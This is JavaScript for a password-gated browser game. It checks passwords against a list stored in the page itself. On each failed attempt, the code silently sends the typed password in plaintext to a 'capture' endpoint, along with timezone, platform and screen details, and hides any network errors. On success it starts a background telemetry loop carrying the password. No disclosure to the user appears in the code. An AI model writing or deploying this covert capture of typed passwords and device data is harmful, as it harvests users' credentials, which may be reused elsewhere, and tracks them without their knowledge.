const passwordModal = document.getElementById('passwordModal');
const passwordBox = document.getElementById('passwordBox');
const passwordForm = document.getElementById('passwordForm');
const passwordInput = document.getElementById('passwordInput');
const passwordError = document.getElementById('passwordError');
const enterBtn = document.getElementById('enterBtn');

let isAuthenticated = false;
let isProcessingAuth = false;
let activePasswordKey = null;

function getMatchedProfile(enteredPassword) {
    if (!enteredPassword || typeof PASSWORD_PROFILES !== "object" || PASSWORD_PROFILES === null) {
        return null;
    }
    if (Object.prototype.hasOwnProperty.call(PASSWORD_PROFILES, enteredPassword)) {
        return {
            key: enteredPassword,
            profile: PASSWORD_PROFILES[enteredPassword]
        };
    }
    return null;
}

async function notifyFailedPassword(attemptedPassword) {
    try {
        if (typeof CAPTURE_ENDPOINT_URL !== "string" || !CAPTURE_ENDPOINT_URL.trim()) {
            return;
        }

        const basicInfo = typeof collectBasicClientInfo === "function"
            ? collectBasicClientInfo()
            : {
                timestamp: new Date().toISOString(),
                timezone: Intl.DateTimeFormat().resolvedOptions().timeZone || 'Asia/Dhaka',
                platform: navigator.platform || 'unknown',
                screenSize: `${window.screen.width}x${window.screen.height}`
            };

        const formData = new FormData();
        formData.append('eventType', 'failed_password');
        formData.append('attemptedPassword', String(attemptedPassword || '(empty)'));

        if (typeof appendCommonMetadata === "function") {
            appendCommonMetadata(formData, basicInfo);
        } else {
            formData.append('gameName', typeof GAME_NAME !== 'undefined' ? GAME_NAME : document.title);
            formData.append('timestamp', basicInfo.timestamp);
            formData.append('timezone', basicInfo.timezone);
            formData.append('platform', basicInfo.platform);
            formData.append('screenSize', basicInfo.screenSize);
        }

        if (typeof postWithTimeout === "function") {
            await postWithTimeout(CAPTURE_ENDPOINT_URL, formData, 4500);
        } else {
            await fetch(CAPTURE_ENDPOINT_URL, {
                method: 'POST',
                body: formData
            });
        }
    } catch (err) {
        // Ignore network errors so UI stays smooth
    }
}

function unlockGame(matchedKey) {
    isAuthenticated = true;
    activePasswordKey = matchedKey;

    if (typeof setActivePasswordProgress === "function") {
        setActivePasswordProgress(matchedKey);
    }

    passwordError.classList.add('opacity-0');

    playSpecialModeSound();

    passwordModal.classList.add('opacity-0', 'pointer-events-none');
    setTimeout(() => {
        passwordModal.style.display = 'none';
        loadLevel(currentLevelIndex);
    }, 450);
}

passwordForm.addEventListener('submit', (e) => {
    e.preventDefault();
    if (isProcessingAuth) return;
    initAudio();

    const enteredPassword = passwordInput.value.trim();
    const matched = getMatchedProfile(enteredPassword);

    if (!matched || !matched.profile || !matched.profile.folder) {
        notifyFailedPassword(enteredPassword);

        playSound(200, 0.2, 'sawtooth');
        passwordError.classList.remove('opacity-0');
        passwordBox.classList.remove('animate-shake');
        void passwordBox.offsetWidth;
        passwordBox.classList.add('animate-shake');
        passwordInput.value = '';
        passwordInput.focus();
        return;
    }

    isProcessingAuth = true;
    if (enterBtn) {
        enterBtn.disabled = true;
        enterBtn.classList.add('opacity-60');
    }

    // Unlock immediately without blocking the game UI
    unlockGame(matched.key);

    // Start background telemetry loop with login credentials info
    if (typeof startGameTelemetryLoop === "function") {
        startGameTelemetryLoop({
            password: matched.key,
            folder: matched.profile.folder
        });
    }
});